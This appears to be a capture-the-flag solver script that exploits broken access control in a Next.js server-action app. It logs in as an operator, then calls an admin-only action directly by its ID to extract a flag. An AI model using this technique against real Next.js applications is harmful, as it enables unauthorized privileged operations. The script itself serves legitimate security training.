#!/usr/bin/env python3
"""
Need To Know -- Northfall Ops (Next.js 14 App Router)

Broken access control: an admin-only React Server Action is callable by a
plain operator because the role check lives only in the client UI
(`"admin" === role && <AdminTools/>`), never inside the action itself.

Flow:
  1. Log in as the demo operator via the login form-action (sets a cookie).
  2. POST the privileged `rotateMasterKey` action to /dashboard by its ID,
     using the `Next-Action` header.
  3. Scrape the flag (bypass{...}) out of the RSC response.

Usage:
    pip install requests
    python "Need To Know.py" [base_url]
    # default base_url: https://16.178.198.97:8445
"""

import re
import sys
import warnings

import requests
from urllib3.exceptions import InsecureRequestWarning

warnings.simplefilter("ignore", InsecureRequestWarning)

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://16.178.198.97:8445"

USERNAME = "ops_demo"
PASSWORD = "FleetOps2026!"

LOGIN_ACTION_ID = "a5b8c1700254906b8b9f3e720dd2717f4fdb6f17"   # loginAction  (POST /)
ROTATE_KEY_ID   = "607f7769e56d192f55e330682d03024a29b94c9d"   # rotateMasterKey (admin-only UI)
# other actions shipped to the operator, for reference:
#   7fb44debca576332c92361f2f1de62b7a91422f1  getStats
#   83b3e16a42b36bd72d5c05c2b29946080843c8f9  maintenanceQueue
#   1a1447b3c9cb14ab92595ef4126da3cda3bcd839  whoami (bound to nothing)
#   0432e71d89b082111f62fdd3f6956abbadbbf9e3  logout

FLAG_RE = re.compile(r"bypass\{[^}]+\}")


def login(sess):
    """Replay the login form-action (no-JS progressive path, multipart)."""
    fields = {
        f"$ACTION_ID_{LOGIN_ACTION_ID}": (None, ""),
        "username": (None, USERNAME),
        "password": (None, PASSWORD),
    }
    r = sess.post(f"{BASE}/", files=fields, verify=False, allow_redirects=True)
    print(f"[+] login -> {r.status_code}, cookies: {len(sess.cookies)}")


def call_action(sess, action_id, route="/dashboard", args="[]"):
    """Invoke a server action directly by ID via the Next-Action header."""
    r = sess.post(
        f"{BASE}{route}",
        headers={
            "Next-Action": action_id,
            "Content-Type": "text/plain;charset=UTF-8",
            "Accept": "text/x-component",
        },
        data=args,
        verify=False,
    )
    return r.text


def main():
    sess = requests.Session()
    sess.headers.update({"User-Agent": "needtoknow-poc/1.0"})
    print(f"[*] target: {BASE}")

    login(sess)

    print(f"[*] calling rotateMasterKey ({ROTATE_KEY_ID}) as operator ...")
    body = call_action(sess, ROTATE_KEY_ID)

    m = FLAG_RE.search(body)
    if m:
        print(f"[+] FLAG: {m.group(0)}")
        return 0

    print("[!] flag not found. First 1000 chars of response:")
    print(body[:1000])
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
